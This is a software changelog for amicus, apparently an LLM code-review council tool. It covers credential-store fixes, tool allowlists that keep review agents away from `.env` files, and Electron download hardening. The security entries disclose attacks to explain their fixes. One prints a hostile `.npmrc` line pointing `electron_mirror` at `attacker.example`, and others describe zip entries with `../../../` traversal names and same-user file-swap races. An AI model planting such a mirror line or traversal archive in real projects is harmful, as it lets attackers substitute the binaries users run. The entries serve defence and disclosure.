  order was advisory — a direct IPC call, such as a CDP automation session on `AMICUS_DEBUG_PORT`,
  could persist an arbitrary unvalidated string into `~/.config/amicus/.env` — or, with an empty
  key, silently blank out a stored one. A refused save is now reported in the key step instead of
  being shown as "Saved ✓". (#212)
- **`amicus key <provider> "   "` now refuses a whitespace-only key instead of storing a blank
  value.** The key store rewrites the existing `<PROVIDER>_API_KEY=` line in place, so a
  whitespace-only key silently WIPED a working credential and reported success — the CLI's
  `if (!keyArg)` guard let it through, and the probe (which trims first) came back as an
  unverified `null` status rather than a 401. Refused at the store boundary, so `amicus key`, the
  setup window and every other caller are covered by one check. `amicus provider add`'s bearer
  (`saveRawEnv`) is refused the same way. (#212)
- The `.env` writers refuse to write the real `~/.config/amicus/.env` from inside a test run
  (`JEST_WORKER_ID` set, `AMICUS_ENV_DIR` unset, and the path inside the real user's amicus config
  dir), throwing `TEST_ENV_WRITE_REFUSED` before any write instead of silently overwriting a
  user's credential. `AMICUS_ENV_DIR` is the opt-out. (#212)
- **A `NO_OUTPUT_BACKSTOP` death report now says why the session probe answered nothing.** The
  engine's `session.status` is a MAP KEYED BY SESSION ID — the SDK's declared contract at the
  pinned `@opencode-ai/sdk`, and what amicus's own poll loop has unwrapped since v4.9.7 — but the
  death-report formatter required a top-level string `type`, so it dropped every real answer the
  engine gave and rendered an EMPTY clause instead. No released build ever printed one: across 27
  CI artifact sets, 240 of 240 backstop reasons carry no session clause at all, which is why ten
  of ten kills on PR #254 said nothing about the engine and the only witness was a debug log CI
  never emits. The probe's own three failures — it was skipped, the read threw or timed out, the
  engine answered with nothing — rendered as the same silence. A reader now sees one of FOUR
  clauses: `(session: idle)`, `(session: busy)` or `(session: retry attempt N — <message>)` when
  the engine had an answer, and `(session: unknown — probe skipped|failed|no-status: <detail>)`
  when it did not. `unknown` is the PROBE-outcome type, not a reading of the session — a probe
  that timed out on a loaded engine is not an observation about the session (#219) — and a real
  engine status renders as itself, so an artifact now separates "the engine reported X" from
  "nobody asked". A session-keyed status answer is unwrapped like the poll-loop probe, on a
  stricter bar: the top-level `type` must be a renderable string, so an empty one can no longer
  hide a real keyed answer. The `no-status` detail names which of the
  three shapes came back (empty status / unrenderable status type / a map with no entry for this
  session). The clause's provenance marker is a private Symbol, so an engine status that happens
  to carry a `probe` field renders as the engine status it is. (#251 item 3, #202)
- **The `thin-cross-review` note counts judges that died, answered empty, answered unusably and
  predate the marker** instead of always claiming "the other judges produced no parseable Stage-2
  block" — on PR #254 round 1 all three missing judges had died at the backstop and none had
  returned an unparseable block, which pointed the reader of `run.json` at the wrong fix. A judge
  that ran to completion and said nothing is no longer reported as a dead process, a judge result
  from a pre-#251 checkpoint is reported as outcome-unknown rather than as a claim, and a bench
  too small to cross-review at all says that rather than blaming judges that never existed. (#202)
- **The still-dead note names the retry's OWN cause** when it differs from the first failure's.
  `run.json`'s dead-leg prose read `the leg ended 'error': NO_OUTPUT_BACKSTOP …; its once-only
  retry also ended 'error'` for a seat whose retry was in fact REFUSED by the provider two
  seconds later — two different deaths rendered as one, with the retry's reason reachable only
  inside `data.reason`. All three arms of `run-retry-notes.js :: retryLegStillDeadNote` (leg,
  wave, missing) now append `: <retry reason>` after the retry's status; an identical, empty or
  absent retry error leaves the text byte-identical to before. (#256)
- **Provider key-management URLs are redacted from death reasons** before they reach `run.json`.
  A refusal carrying `https://openrouter.ai/workspaces/default/keys/<64 hex>` — a key identifier
  inside the owner's account, not the key — was published unredacted inside the CI evidence
  artifact. `src/utils/redact-provider-error.js` replaces an id of 32 characters or more with
  `<redacted>` in a `/keys/<id>` path segment and in a `?key=`/`keys=`/`api_key=`/`apikey=`/
  `token=`/`access_token=` query parameter — both rules case-insensitive, both admitting
  percent-encoded ids, and both admitting a dot INSIDE an id but never as its last character, so a
  sentence's trailing period is not swallowed — and is applied where engine-authored text ENTERS a leg's death reason in
  `src/headless.js` (the assistant message's error, and the engine-log excerpt on a no-output
  backstop). Every death-reason assignment site in `headless.js` and `sidecar/fanout-leg*.js` is
  enumerated and classified by the origin of its text in
  `tests/utils/redaction-perimeter.test.js`, so a new site fails the suite rather than quietly
  bypassing redaction. Figures, doc links, short `/keys` paths and bare hex in prose — run ids,
  shas, session ids — are untouched. (#256)

> Deferred from #256 to the verdict-surface PR: classifying a provider refusal distinctly in the
> census and report (issue Ask item 3) — it changes the verdict schema.

## [4.11.0] - 2026-09-16

### Added

- **`amicus aliases --review --owner`** (maintainers) — the same picker over the SHIPPED pins:
  every route of every pin, one pass per gateway namespace, judged against the live catalog;
  accept writes `src/utils/curated-pins.json` (validated, atomic) and stamps `verifiedOn`; an
  optional ruling per changed pin is prompted after the walk; a routes-disagree summary closes
  it. The write refuses (compare-and-swap) when the file changed on disk since the session
  loaded it, and the session then exits 1 and asks for a restart; a run in which no namespace
  could be reviewed also exits 1. Gated on the amicus source checkout + a clean working tree + a
  terminal, so `git diff` is the review surface and nothing ships until it is committed. No
  follow, no dismiss in owner mode. (#238 D3/D4/D8)
- **`amicus aliases`** flags a pin that names a RETIRED alias (`⚠ retired <date>`, ruling on the
  next line) instead of rendering it as a plain custom pin; `--json` carries `retired`; the
  picker's "Nothing to review" line counts such pins instead of calling them up to date. (#238 D8)
- **`amicus models --check`** prints an informational `newer sibling:` line for each cardless
  shipped pin with a strictly newer same-tier sibling in the catalog (over the §5-gated ids), and
  its shipped-pin drift hints now point at `amicus aliases --review --owner`. Exit code and
  `--strict` unchanged. The sibling comparator (`model-id-siblings.js`) is now consumed by the
  picker, the CI pin gate AND `models --check`. (#238 Q7)
- **`amicus doctor`** gains a `curated-pins` ("Shipped pins") row: pin count, newest
  `verifiedOn`, and how many shipped pins sit behind the catalog cache; in the amicus source
  checkout it names the reset command (`node bin/amicus.js aliases --review --owner`) so owner
  mode is one `doctor` away. Installed copies see the facts only. (#238 Phase 2 follow-up)
- **A once-a-day alias notice and a weekly background catalog refresh** (#238 D5, Q1/Q5/Q8). After
  any command run in a terminal, one stderr line — `2 alias updates available — amicus aliases
  --review` — when the cached catalog shows updates waiting (at most once per 24 h; never computed
  from the network). After a command that exits 0 with a
  cached catalog older than seven days, the same keyed refresh `amicus models --refresh` performs
  runs detached in the background (at most one is started per day, and only when that start could
  be recorded; a failed attempt is retried a day later, not per
  command; no cache at all is not refreshed —
  `setup`/`doctor`/`models` create it). One predicate gates both: a
  terminal on stdin, not `--json`/`--quiet`, not `amicus mcp`/`update`, not CI, `AMICUS_NO_NETWORK_PROBES`
  not `1`, `aliasReview.autoRefresh` not `false` — no new environment variable — and `amicus
  aliases` itself, which shows the count in its own footer, gets no notice. `amicus aliases`'
  footer names the state (`background catalog refresh: on (weekly) — catalog is 3 days old`); the
  `amicus models --refresh` hint that line replaces now rides only when nothing else will refresh
  (the background refresh off and the catalog older than a day); `--json` carries
  `backgroundRefresh: { enabled, disabledBy }`. The hook never writes `config.json` — its two
  timestamps live in `alias-notice-state/` beside the catalog cache (atomic writes; safe to
  delete), and when a stamp cannot be written there neither the notice nor the refresh runs (the
  refresh's output lands in `last-refresh.log` there).
- **The notable list** (#238 D7, editorial half) — `curated-pins.json`'s `notable` entries are shipped
  `add <alias> → <id>` proposals for models no sibling rule can reach (a new vendor or family, never
  a new version of a pinned model); the list ships empty — the rule and its gate are the
  deliverable; the curation rule and the content gate that enforces its
  mechanical half live in docs/usage.md (Owner mode) and `tests/utils/curated-pins-notable.test.js`.
- **Setup window — "Needs review" section and per-row state (Electron):** the Model Routing
  step now shows every alias as `following` or `pinned` with the right remove control
  (`unpin` on a curated pin, `×` on a custom alias — both remove the key), and a **Needs
  review** section above the list renders the same proposals `amicus aliases --review`
  walks, with the picker's choices as buttons (accept a newer sibling, follow the shipped
  pin, use a replacement, add a notable model, choose… from the alias's picker narrowed to the
  vouched catalog ids, dismiss). Everything is staged and written by Finish through the wizard's
  one sink — in one write: a rejected Finish has written nothing; the Review step lists it. A
  stale catalog disables the catalog-vouched buttons and says why; an unavailable catalog shows a
  banner, never an empty section. (#238 D9, R1)
- **`amicus aliases --ui`** opens the setup window on the Routing step. (#238 D4)
- **Electron wizard live-pick announcement (Q9):** the Models step's write-preview says
  `follows the shipped recommendation` or `live flagship differs from the shipped <id> —
  pinned` for the picked card, and a default merely restored on reopen is no longer re-written
  to the live flagship on Finish — the wizard writes only what you actively chose, and a write
  equal to the shipped pin is a follow (no key), on screen and on disk. When the Routing step
  has staged anything for the alias your default names (an unpin, an accepted proposal, an edit),
  Finish keeps that and does not apply the Models step's pick over it — the Routing step is the
  last word on an alias. (#238 Q9, §6.5; R-P3-13)

### Changed

- The shipped pins, the retired list and the (empty) notable list moved from
  `src/utils/curated-models.js` into the data file `src/utils/curated-pins.json` (`pins` with
  per-gateway `routes` + `verifiedOn` + optional `ruling`/`gatewayOnly`; `retired`; `notable`).
  No behaviour change: every builder is byte-identical over the same data (frozen fixtures), and
  `curated-models.js` keeps the match rules. The `retired`/`notable` inputs the review engine
  already accepted are now supplied from the file. The validator checks calendar-valid dates and
  known provider keys on every route; rulings are stored as one sanitized line; route ids must be
  concrete releases in the pinnable charset (`A-Za-z0-9._:/-`), and OpenRouter `~…-latest`
  pointers are refused by name. (#238 D8, Appendix A)
- **Shipped pins moved (the first `aliases --review --owner` baseline, 2026-09-15):** `gemini` →
  gemini-3.8-flash (both routes), `fable` → claude-fable-5.1 (OpenRouter) / claude-fable-5-1
  (Anthropic direct, authored by hand), `qwen-flash` → qwen3.8-flash, `minimax` → minimax-m3,
  `grok` → grok-4.20. A following alias picks these up on upgrade; a pinned one is offered them
  by `amicus aliases --review`. The hardcoded Anthropic floor in `model-fetcher.js` (the ids the
  direct API genuinely serves) moved with fable: `claude-fable-5` → `claude-fable-5-1`. (#238 D3)

### Fixed

- **Setup window: deleting a saved custom alias did nothing.** The `×` on a custom alias that
  was already in `config.json` struck the row through but staged no write, so the alias
  survived Finish (a silent no-op). It now stages the removal; a route added in the same
  session is simply dropped. (#238 Phase 3, found while wiring R1)

## [4.10.0] - 2026-09-14

### Added

- **`amicus aliases`** — your model aliases as a standing command: `following` (the shipped
  pin, moves with releases) vs `pinned` (yours), grouped by vendor; `--review` walks every
  proposal in a numbered picker (accept a newer same-tier sibling, follow the shipped pin,
  choose another catalog id, skip, or never ask again — no copy-paste); `--json` for scripts.
  Without a terminal `--review` prints the list, says it is interactive, and exits 1;
  `--unpin <name>` removes a pin (a curated name goes back to following, a custom name is
  deleted); refuses instead when `name` is also your (non-curated) `config.default`, so a
  delete can never leave the default dangling on a key that no longer resolves — pick a new
  default first. The sibling comparator behind "newer same-tier sibling" (and shared with the
  CI alias-pin drift gate, `scripts/check-ci-alias-pins.js`) never reads a size/variant token
  glued to a number (`20b`, `8x22b`) as a version, so a differently-sized variant is never
  offered as a sibling of another. (#238, #249)

### Changed

- **A curated alias follows the shipped pin unless you pin it.** A name absent from
  `config.aliases` resolves to the pin amicus ships (this is how the merge always worked);
  a present key is a pin. On save, a key equal to the shipped pin is dropped with a Notice —
  every alias still resolves to the same id it did before. The setup wizard no longer seeds
  the 21 curated ids; it pins only the default you chose, and only when its live flagship
  differs from the shipped pin, and says so. (#238 D1/D6/Q9)
- **The drift report cannot propose a downgrade.** `models --check`'s family fallback-drift
  line ignores non-authoritative catalog rows and is silent when the OpenRouter namespace was
  rejected this run. (#238 §5)
- The `--add-alias` copy-paste hints in `models --check`, model validation and alias repair now
  point at `amicus aliases --review` where the alias is reviewable there. (#238 D4)

## [4.9.8] - 2026-09-13

### Changed

- **Council legs run as two per-run agents with an explicit tool allowlist.** Stage-1 seats and
  their retries run as `council-seat` — task mode defaults to `webfetch`, review mode to no tools,
  and `--tools <a,b,c>` (MCP: `tools`) opts more in, validated against the engine's own declared
  ids before any leg launches; repair, judge, debate and chair legs run as `council-support` with
  no tools at all. `task` and `skill` are refused (they spawn or escape the session), as are
  `edit`/`write`/`apply_patch`/`question`/`invalid`; `--agent Plan|Build` is the escape hatch
  (`Plan` = the pre-4.9.8 behaviour: edits denied, reads/searches/shell allowed). A local tool
  needs `--out-dir` outside the project tree and scopes the seats to the tree with
  `external_directory: deny`. With `read` opted in the seat is denied `.env`, `.env.*` and
  `.envrc` files at the engine (the match is case-sensitive on Linux; the deny rules are
  measured to render after the seat's own read allow; the refusal itself is exercised by the
  release ritual's live run); `grep` and `bash` have no per-file fence. `bash` is outside
  every fence (run directory, home, network) and the CLI says so when it is opted in; the CLI
  also prints a Notice for `grep`/`glob` (no per-file fence) and for `--agent Plan` (every leg
  can run commands); `tools: null` is treated as unset like `agent: null`; an `--agent` run's
  directory stays inside the project; `--tools` and `--agent` cannot be combined; `todowrite`
  counts as a tool that never touches the tree. After registration, the run also reads back
  what the engine actually rendered for each council agent — over the run directory, its
  `_scratch` support-leg directory, and the project tree when local — and refuses before
  launch if an `opencode.json`/`.opencode/agent` file the engine loads for that directory (the
  tree's, or your global config) widened it, or if the engine cannot be asked at all
  once verification can run — including when the run's own shared OpenCode server fails to
  start: a default (non-`--agent`) run now refuses before any launch instead of falling back,
  and the per-wave fallback servers that used to absorb that failure for every run now serve
  only an `--agent` run, whose verification is skipped by design; a reviewed tree's own config
  was measured to merge into the registered agent by key order (ruling P2-R33; the
  unconditional refusal on an unverifiable engine, a failed shared-server start included, is
  P2-R38/P2-R43, `_scratch` coverage is P2-R39, and the external_directory exemption for the
  engine's own tool-output cache — resolved XDG-first, matching `auth-json.js`/`engine-log.js`
  — is narrowed by P2-R40/P2-R42). The tripwire also verifies the council agents' non-permission
  surface (prompt, model, sampling, options, mode) as rendered, since a tree can set those too
  (P2-R53); a council agent is registered by replacing any same-name entry; the local-tool
  placement rule compares physical paths, so a run directory reached through a symlink into the
  project is refused (P2-R54); the CLI prints a Notice for `read` naming its exact fence;
  `tools: null` over MCP is unset (P2-R55).
  Two of the three leg-loss classes in the 2026-09-11 study shared one
  precondition — a seat reached for a tool it did not need (gemini `grep`/`glob` over the global
  install, cohere `task {}`) — and this closes that door. Previously every leg ran as the engine's
  `Plan` agent, which denies file edits but leaves the rest of the tool set available (the
  study saw seats reach for `grep`, `glob` and `task` under it). (`docs/council.md` § Tool
  access; spec §4; PR 2 of 3.)

### Fixed

- **Headless legs are no longer declared complete while the engine is still answering.**
  The stable-idle heuristic (`headless.js`, the v4.4 B4 "measured defect site") now
  defers to `session.status`: while the engine reports `busy` (or `retry`, provider
  backoff) and no tool call is live, flat output is treated as activity rather than
  silence, and the leg waits for its message to finalize. In-flight reasoning and text
  are invisible to the poller, so a seat that narrated between tool calls and then
  answered for longer than 60 s was harvested mid-answer — three complete council
  deliverables were discarded 39–107 s before they finished in the 2026-09-11
  study (run D0), and the run reported `complete` with no degrades. The B4 bounded
  tool-settle ceiling is unchanged and still governs whenever a tool call is live. When
  `session.status` is unavailable the heuristic runs as the fallback it was always meant
  to be. The trade is explicit: a busy-but-wedged (or permanently retrying) leg that
  already produced output now runs to its `--timeout` (15 min default) and is named
  `timeout`, instead of being declared complete at 60 s on a stub; the debug trace
  names the veto once per flat stretch (and again whenever a non-zero count is reset,
  e.g. a status flip-flop) and the exit line records the last engine status. When the
  fallback heuristic ends an unfinalized message the leg logs a warning naming the
  status it saw, and a retry whose next attempt lies beyond the leg deadline ends the
  leg at once as `RETRY_BEYOND_DEADLINE` instead of holding the seat (never once the
  last message has finalized — that leg completes normally — and never while a tool
  call is live, where the tool-settle ceiling governs).
  (`docs/superpowers/specs/2026-09-11-council-leg-completion-design.md` §3; PR 1 of 3.)
- **A seat whose findings nothing could verify is now visible in the report and in the verdict
  census.** When a Stage-1 response carried no parseable findings block and the bounded repair
  supplied one, the seat's `runStats` row has carried `findingsUnverified: true` since the repair
  contract landed (LC-11) — through `tally.json` and `verdict.json` — and died at the renderer:
  `report.html`'s **What was lost** table held only the degrade sink's records (dead legs and the
  like), and `seatsReviewed` counted the seat as a full reviewer. Now the report (Markdown and
  HTML) gains one **What was lost** row per such seat (channel `unverified-repair`: *seat X's
  findings came from a repair of a response with no findings block — nothing verified them*) and
  one per refused repair (channel `repair-refused`, naming the code), derived from `runStats` when
  the report is built — so `amicus council report` on an older `verdict.json` shows them too, and
  nothing in `run.json`, the exit code or the degrade sink changes. `verdict.json`'s census gains
  two numbers, `seatsReviewed: {reviewed, unverified, refused, of}` (always written, never more
  than `reviewed`; older documents still validate) — `refused` (council #248 round 2) counts
  seats whose repair was refused: they tallied no findings and would otherwise read as full
  reviewers on every gate surface, and the council-review check title and sticky comment print
  `(N unverified)` and `(N refused)` when non-zero. A run also prints one `Notice:` line on
  stderr at the end naming its unverified and refused seats, so a local run is no longer silent
  about them; the exit code and every artifact are unchanged. The wording never says "stub":
  the flag also fires on a real review whose trailing JSON block was malformed. Study run D0
  (three narration stubs, three repairs) now reads `{reviewed: 3, unverified: 3, refused: 0,
  of: 3}` in `verdict.json` — `seats reviewed: 3 of 3 (3 unverified)` in the sticky comment
  — with three rows in the report, where it read `{reviewed: 3, of: 3}` and nothing. (#242;
  `docs/superpowers/specs/2026-09-11-council-leg-completion-design.md` §5; PR 3 of 3.)

## [4.9.7] - 2026-09-09

Three findings deferred from the v4.9.6 cut, and the two open questions filed beside them. The
council run that raised the three reviewed at **2 of 4 seats**, so each carried the weight of two
seats — and on the one that mattered most, the filing turned out to be right about the defect and
wrong about the fix.

### Fixed

- **A promote can no longer delete a working install that was cross-installed for another
  platform.** v4.9.6 captured and restored a `path.txt` naming another platform's executable, but
  the guard that decides whether a `dist/` may be removed in place still asked only about THIS
  platform's default name. On a package installed through `npm_config_platform`, a promote whose
  retirement rename failed therefore restored the pointer and deleted the tree it pointed at —
  reproduced against the shipped code with a real filesystem and only `renameSync` injected to
  throw the EPERM the fallback exists for.

  The guard now judges by what `path.txt` actually names. **As a union with the platform default,
  never as a replacement** — which is the part the finding did not say, and implementing its
  sentence literally destroys a working `dist/electron.exe` on three shapes the old guard protected:
  a whitespace-only `path.txt`, one with a trailing newline (`existsSync` of a name ending in `\n`
  is false on Windows), and a TRUNCATED one — `electr`, the shape this function's own best-effort
  put-back can leave. The platform-default arm runs first and is unchanged, so the set of trees a
  promote will delete can only ever shrink.

  The `path.txt` name additionally has to be **contained** in `dist/` and has to be a **file**: a
  `path.txt` of `..`, `.` or `../SIBLING` names something that exists but that the delete never
  touches, and every truncation of the darwin name (`Electron.app`, `Electron.app/Contents`,
  `.../MacOS`) is a real directory — accepting either would refuse every promote forever while
  reporting that `dist/` "holds a usable Electron.app". The refusal message now names the executable
  that was found rather than the one that was looked for, because `docs/troubleshooting.md` tells
  the user that refusal means the tree holds a usable executable.

  An **unreadable** `path.txt` now refuses rather than guessing; an absent one still heals. The rule
  itself moved to `src/sidecar/electron-exe-rel.js` and `resolveElectronBinary` now calls it, with a
  table-driven test asserting both sides agree over seven `path.txt` shapes on three platforms with
  and without `ELECTRON_OVERRIDE_DIST_PATH`. Two copies of one rule are what let these drift, and
  the finding's own words for the defect were "did not carry one function over".

- **(docs)** `.github/workflows/ci.yml` claimed `--omit=optional` "skips the Electron download". It
  skips the optional *package*; there is no download on the default path to skip, because
  `electron@43.1.1` ships no install script at all. Measured on run `34246117877` across all three
  runner platforms.

### Security

- **The rescue boundary now reads BOTH tables an archive declares its entry names in.** A zip
  carries its names twice — in the central directory and in each local file header — and amicus
  read only the first. An archive can blind that one while leaving every local header whole: cutting
  the tail off does it by accident, and four one-field edits to a *complete* end-of-central-directory
  record do it on purpose. Measured against the real extractor with the hatch armed, **seven such
  archives carrying a `../../../` entry reached a native extractor, and two ran to completion and
  promoted the result.** Nothing escaped only because the Windows tools refuse `..` themselves — the
  exact reliance this subsystem says amicus will not make.

  The two tables can also disagree, and the tools do not agree on which to believe: measured,
  `tar.exe` wrote the name from the local header while `Expand-Archive` wrote the one from the
  central directory. A refusal in either table now refuses the archive.

  **It costs no measured availability.** On six real Electron artifacts the local walk enumerates
  every name in 0-1 ms and agrees with the central table entry-for-entry; on a truncated archive,
  where the central walk goes blind, it still reads them all. The archives this rescue exists for
  are still rescued. And the notice printed before a spawn now says *which* names were checked —
  all of them, some of them, or none — because a real artifact truncated by a few kilobytes leaves
  both walks incomplete while every name it found was read and cleared, and a two-state notice would
  have claimed nothing was checked over dozens that were.

  **Two council rounds then found the first cut of this incomplete, and the second cut of it
  incomplete again — both in the same direction.** A walk that could not follow the chain used to
  STOP, and an entry it never reached is an entry it cannot refuse: a lying size jumped one, and
  later a *standard* data-descriptor entry (general-purpose bit 3 with a zero size — an ordinary
  streaming encoding, not a malformed one) hid everything behind it. Neither needed an exotic
  archive. So the walk now DEMOTES its claim and keeps going wherever it still has an offset to
  follow — because a name it can still read is a name it can still refuse — and where it genuinely
  has none, it SWEEPS the region it could not reach for local headers and puts their names through
  the same rule. It can only add refusals, so an archive that is rescued today stops being rescued
  only if it declares a hostile name. **The practical consequence for a user: an archive carrying a
  traversal name behind an unreadable point is now refused where it previously reached the native
  extractor.**

  The claim "every name was checked" also became a conjunction rather than a disjunction. The two
  tables carry different names and the two extractors read different ones, so one readable table
  never meant both were clean — measured, a stopped local walk beside a benign central directory
  reported all-clear and printed nothing while `tar.exe` reached a `../../../` entry only the local
  table carried.

### Added

- **A macOS job that runs the real extract path over the real Electron `.app` artifact**
  (`.github/workflows/darwin-bundle.yml`, `scripts/probe-darwin-extract.js`). v4.9.6 shipped a
  symlink target-escape check that `extract-zip` does not have, and disclosed that it might *reject*
  a layout that previously worked. **It does not** — measured against the real
  `electron-v43.1.1-darwin-arm64.zip`: 585 records, 14 symlinks, every target relative, none with a
  `..` component, none absolute, and none of the 585 entry names traversing a symlinked component.
  The linux artifacts hold zero symlink entries, so that path is unreachable there at all.

  What was left was coverage rather than risk, and the job closes it: a real `symlinkSync`, a real
  `realpathSync` behind the chain control, the absolute-target branch on POSIX arithmetic, and
  `Electron --version` loading the framework through two of the fourteen links. Ten assertions, each
  naming the one-line mutation it catches. The parity diff against `@electron-internal/extract-zip`'s
  own tree ships **report-only** on its first cut — that comparison has never been measured, and a
  gate that has never been run once is not evidence.

### Changed

- **The claim that the native extractors refuse traversal themselves is now re-measured on every CI
  run, instead of being asserted once.** That claim is the compensating control the rescue's
  boundary leans on, and a claim nothing re-measures is a claim that rots.
  `tests/sidecar/native-extractor-containment.test.js` drives 12 escape shapes through every
  strategy that resolves on the machine. Newly measured this way: Info-ZIP `unzip` contains its own
  escapes by stripping them, and GNU `tar` cannot read a zip at all — both were previously written
  down as unmeasured. **`ditto`, the first macOS strategy, is now the only unmeasured one**, and the
  macOS runner already in the matrix measures it the first time this suite runs there.

  A proposed runtime "fence" around the Electron package directory was **refused rather than
  deferred**, and the reasons are recorded because they were measured: a names-diff fence is blind
  to an overwrite of `dist/electron.exe` or `path.txt`; and signalling a breach through the
  available channel deletes the user's cached artifact and reports it corrupt — which a *false*
  breach, reachable from a concurrent provision, would then do to the air-gapped machine this whole
  feature exists for.

  Half of the finding that prompted it was already false: everything the rescue writes lives under a
  private incoming directory that is deleted unconditionally, so only an absolute write outside that
  tree survives a failed strategy. Two shipped documents said otherwise and are corrected. The child
  now also runs with that directory as its working directory — measured neutral, and it costs a line.

- **The CI council bench reserves 64,000 output tokens per leg instead of the engine's 32,000
  default** — for every PR whose base carries the change. The alias map is fetched from the BASE
  REF, so a branch cannot change the reviewers of its own PR; the config therefore lands on `main`
  separately and takes effect for runs opened after it, never for the branch carrying it. Measured:
  the run on the PR that first carried this reported `outputBudget is unset` and lost a seat at the
  32,000 default exactly as before. Across the five paid council runs on the v4.9.6 branch the bench averaged **2.8 of 4
  seats**, and four of the six lost seats died at the reservation with `finish: 'length'` and
  0–651 usable output tokens.

  **64,000 is measured, not chosen.** Against the pinned engine with the bare descriptors CI
  registers, it lands unclamped on all four seats and the chair in both catalogue states. The
  binding ceiling is **65,536**, and on a cold read it is shared by **two** rows — the chair and
  `deepseek-v4-flash-0731` — not by the chair alone: the flag at 100,000 arrives as
  `max_tokens 65536` on both. A budget above it would land in full on three seats while two were
  silently clamped, and a run would stop reserving one number. The pre-flight step now fails before
  any spend on a budget above the ceiling or on one amicus would reject and silently replace with
  32,000; the alias map's own validator inspects aliases only, so nothing caught that before.

  **What it does not fix, said up front:** the other two lost seats — and ten of the eleven failed
  first attempts — produced nothing at all and never reached a reservation. Expect roughly 3.6 of 4,
  not 4 of 4. Read the death class rather than the seat count: three of the four targeted legs ran
  529–596 s of a 960 s leg cap, so an `OUTPUT_LENGTH` death can convert into a generic timeout,
  which is the same lost seat with a worse diagnosis. The leg cap deliberately did not move in the
  same change — raising it busts the 75-minute job cap, and a bust cancels the job, which deletes
  the run-directory artifact every diagnosis of this class rests on.

## [4.9.6] - 2026-09-08

*Amicus never itself writes, or reports as verified, bytes it did not hash.*

v4.9.5 hashed the Electron artifact **at a path** and then handed **that path** to an extractor,
which re-opened it. Anyone able to write the Electron cache directory — running as the same user —
could substitute the bytes in between, and the swapped archive was extracted and launched. Three
remedies were tried and two were defeated by measurement before one held; the failures are recorded
below because they are the useful part.

### Security

- **The artifact is read once, into memory, and never re-opened (#237).** One `open`, `fstat` on the
  descriptor rather than `stat` on the name, positional reads into a single Buffer, sha256 over
  **that Buffer**, extraction from **that Buffer**. There is no second path resolution left to race:
  instrumenting every path-taking call across a full repair records exactly one `openSync` of the
  artifact, and poisoning the file on disk afterwards cannot alter the hashed bytes. Both the cached
  and the downloaded routes go through it.

  **What was tried first, and why it failed** — because "we staged it privately" is the intuition
  this release exists to correct:
  - *Rename into a private directory.* A rename moves a directory **entry**, not an inode. An
    attacker who hard-links the cache entry keeps a name for the same bytes and writes through it
    after the rename.
  - *Copy into a `0700` directory under the system temp.* `0700` excludes **other** users, not the
    one the threat model actually assumes. Worse in practice: the directory prefix was fixed and
    discoverable on a first `readdir`, and on Windows the `chmod` was skipped entirely, so the mode
    was never even attempted.
  - *A retained file descriptor.* Not custody either: a same-user `writeFileSync` truncates and
    rewrites the **same inode**, and the held descriptor then reads the substituted bytes.

- **The last-resort Electron installer is deleted.** It performed its own download and extraction,
  bypassing every control this release adds; it pinned checksums out of the **scanned** directory,
  reopening the anchor hole v4.9.5 closed; and it extracted with no stall bound at all. Its one
  claimed justification — that amicus's dependency tree might fail to resolve `@electron/get` where
  Electron's own tree succeeds — was measured false from both resolution paths.

- **A native-extractor rescue exists, but only behind `AMICUS_ALLOW_UNVERIFIED_ELECTRON=1`.** Every
  OS extractor takes a **path**, so using one means writing bytes down and letting a child process
  open them — the exact custody the rest of this release establishes. That trade is available only
  under a flag whose documented meaning is already "I accept Electron bytes amicus cannot vouch
  for", it is announced on stderr **before** the child is spawned in the terms above rather than as
  a safe operation, and its result is always marked `unverified` even when the artifact's own sha256
  matched. It fires on one classified failure — the extractor's positive "this archive is bad"
  verdict — and on nothing else: a path-traversal refusal stays terminal and does not even mention
  the flag, because inviting a retry would be laundering a security refusal through a human.

- **`yauzl` is now a declared dependency.** It previously resolved only through `extract-zip`, which
  is the shape of the v4.5.2 outage this project already recorded.

- **The repo-plantable Electron mirror names are scrubbed around amicus's own in-process download**,
  not only the (now removed) child spawn. Measured against the installed library rather than
  assumed: on the pinned route all twenty reads land inside the scrub window and none after. A
  contract test re-runs that measurement on every suite run, so a library that moves a read past an
  `await` fails here rather than in the field.

### Fixed

- **A promote can no longer cost you a working install.** `path.txt` is written **first**, while
  `dist/` is still whole — its value never depended on the new tree — and a failure there refuses
  the promote instead of leaving a replacement Electron the npm entry point cannot resolve. A
  `path.txt` naming another platform's executable (an `npm_config_platform` cross-install) is
  captured and restored on every failure exit.
- **The in-memory extraction is bounded and actually stops.** The idle bound arms on **bytes the
  destination accepted**, so a single large file on slow storage is not mistaken for a stall, and
  firing it aborts the pipeline rather than merely reporting a failure while the work continues.
- **Extraction litter is swept.** Incoming and retired trees from an interrupted promote no longer
  accrete in the Electron package.

### Known limits, stated rather than implied

- **The symlink handling is unverified on macOS and Linux.** The darwin artifact is an `.app` bundle
  containing real symlinks, and the target-escape check added here is a behaviour `extract-zip` does
  not have — it could reject a layout that previously worked. It could not be exercised on the
  machine this was built on.
- Peak memory during a repair rises to roughly 210–260 MB, floored at the artifact size.
- Unchanged from v4.9.5: `registry=` in a hostile `.npmrc` dominates every control here and amicus
  cannot close it; Electron's own npm postinstall runs before any amicus code; nothing verifies the
  binary at launch — this closes acquisition, not custody of what is already installed; and where no
  published digest covers an artifact at all, those bytes are extracted and marked `unverified`
  rather than refused.
- Three findings from the final review are deferred to 4.9.7 and filed in `BACKLOG.md`: a failed
  `dist` retirement can still delete a working install whose `path.txt` names another platform's
  executable; a truncated archive whose entry names cannot be read reaches the native rescue; and
  the rescue's cleanup does not reach writes a native tool makes outside its own directory.

## [4.9.5] - 2026-09-07

*A repository you cloned could choose which bytes became your Electron.*

npm exports an `.npmrc` key it does not recognise to every child process it spawns, so a repository
containing one line — `electron_mirror=http://attacker.example/evil/` — reaches `npx -y amicus@latest`
as `npm_config_electron_mirror`. `@electron/get` reads that name **above** its own default
(`artifact-utils.js`), and validates the download against a `SHASUMS256.txt` fetched from the *same*
redirected host, so the checksum verified the attacker's file against the attacker's checksum. Amicus
passed no digest of its own. Amicus's own skills, troubleshooting page and Claude Code registration
all invoke it as `npx -y amicus@latest`, whose npm prefix is whatever directory you are sitting in.
Amicus then launches the extracted binary for the GUI. Every link was measured, end to end.

### Security

- **The Electron artifact is now pinned to the digest Electron publishes, on both routes (#236).**
  Four controls, each independently testable:
  - **The download carries `checksums`**, read from `checksums.json` inside the Electron npm package —
    the same anchor Electron's own installer uses. With a digest supplied, `@electron/get` writes a
    **local** `SHASUMS256.txt` and never fetches one, so a redirected mirror can still serve bytes but
    they must match what Electron published. This is the control that breaks the chain.
  - **A cached artifact is hashed before it is extracted.** That route runs *first* — on every
